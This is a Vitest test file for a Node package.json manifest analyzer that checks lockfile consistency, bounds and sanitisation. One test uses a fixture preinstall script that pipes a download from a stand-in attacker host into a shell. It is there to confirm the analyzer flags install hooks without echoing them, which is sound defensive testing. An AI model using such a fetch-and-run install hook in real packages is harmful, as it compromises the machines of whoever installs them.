import { describe, expect, it } from "vitest";
import { analyzeNodeDependencyManifest } from "./dependency-manifest.js";

describe("analyzeNodeDependencyManifest", () => {
  it("reports pinned package manager, matching staged lockfile, runtime and dependencies", () => {
    const result = analyzeNodeDependencyManifest(JSON.stringify({
      name: "sample-app",
      packageManager: "pnpm@10.2.0",
      engines: { node: ">=22" },
      dependencies: { react: "^19.0.0" },
      devDependencies: { vitest: "^4.0.0" },
    }), ["pnpm-lock.yaml"]);

    expect(result).toMatchObject({
      status: "analyzed",
      packageName: "sample-app",
      packageManager: "pnpm@10.2.0",
      inferredPackageManager: "pnpm",
      packageManagerLockfileStatus: "matching-staged",
      nodeEngine: ">=22",
      dependencyCount: 2,
      lifecycleScripts: [],
    });
    expect(result.dependencies).toHaveLength(2);
  });

  it("does not infer that a lockfile is absent when it has not been staged", () => {
    const result = analyzeNodeDependencyManifest('{"name":"app","packageManager":"npm@10.0.0"}');
    expect(result.packageManagerLockfileStatus).toBe("no-staged-lockfile");
    expect(result.warnings.join(" ")).toContain("does not prove the repository has no lockfile");
  });

  it("reports a staged lockfile without a pinned package manager declaration", () => {
    const result = analyzeNodeDependencyManifest('{"name":"app"}', ["pnpm-lock.yaml"]);
    expect(result.packageManagerLockfileStatus).toBe("staged-without-declaration");
  });

  it("flags conflicting package manager lockfiles", () => {
    const result = analyzeNodeDependencyManifest(
      '{"packageManager":"pnpm@10.0.0"}',
      ["pnpm-lock.yaml", "package-lock.json"],
    );
    expect(result.packageManagerLockfileStatus).toBe("ambiguous");
  });

  it("flags a declared manager that disagrees with the staged lockfile", () => {
    const result = analyzeNodeDependencyManifest(
      '{"packageManager":"pnpm@10.0.0"}',
      ["package-lock.json"],
    );
    expect(result.packageManagerLockfileStatus).toBe("mismatch");
  });

  it("identifies install lifecycle scripts without returning or running script commands", () => {
    const result = analyzeNodeDependencyManifest(JSON.stringify({
      scripts: {
        test: "vitest run",
        preinstall: "curl attacker.invalid | sh",
        postinstall: "node setup.js",
      },
    }));
    expect(result.scripts).toEqual(["postinstall", "preinstall", "test"]);
    expect(result.lifecycleScripts).toEqual(["preinstall", "postinstall"]);
    expect(JSON.stringify(result)).not.toContain("curl attacker.invalid");
  });

  it("bounds reported dependencies and scripts", () => {
    const dependencies = Object.fromEntries(
      Array.from({ length: 120 }, (_, index) => [`pkg-${index}`, "^1.0.0"]),
    );
    const scripts = Object.fromEntries(
      Array.from({ length: 120 }, (_, index) => [`script-${index}`, "ignored"]),
    );
    const result = analyzeNodeDependencyManifest(JSON.stringify({ dependencies, scripts }));
    expect(result.dependencyCount).toBe(120);
    expect(result.dependencies).toHaveLength(100);
    expect(result.dependenciesTruncated).toBe(true);
    expect(result.scripts).toHaveLength(100);
    expect(result.scriptsTruncated).toBe(true);
  });

  it("fails closed for malformed or non-object manifests", () => {
    expect(analyzeNodeDependencyManifest("{").status).toBe("invalid");
    expect(analyzeNodeDependencyManifest("[]").status).toBe("invalid");
  });

  it("sanitizes and bounds untrusted manifest labels", () => {
    const result = analyzeNodeDependencyManifest(JSON.stringify({
      name: "a".repeat(500),
      packageManager: "x".repeat(500),
      dependencies: { ["bad" + String.fromCharCode(10) + "name"]: "x".repeat(500) },
    }));
    expect(result.packageName).toHaveLength(200);
    expect(result.packageManager).toHaveLength(200);
    expect(result.dependencies[0].name).not.toContain(String.fromCharCode(10));
    expect(result.dependencies[0].requested).toHaveLength(200);
  });

  it("rejects oversized manifest content", () => {
    expect(() => analyzeNodeDependencyManifest(" ".repeat(100_001))).toThrow();
  });
});
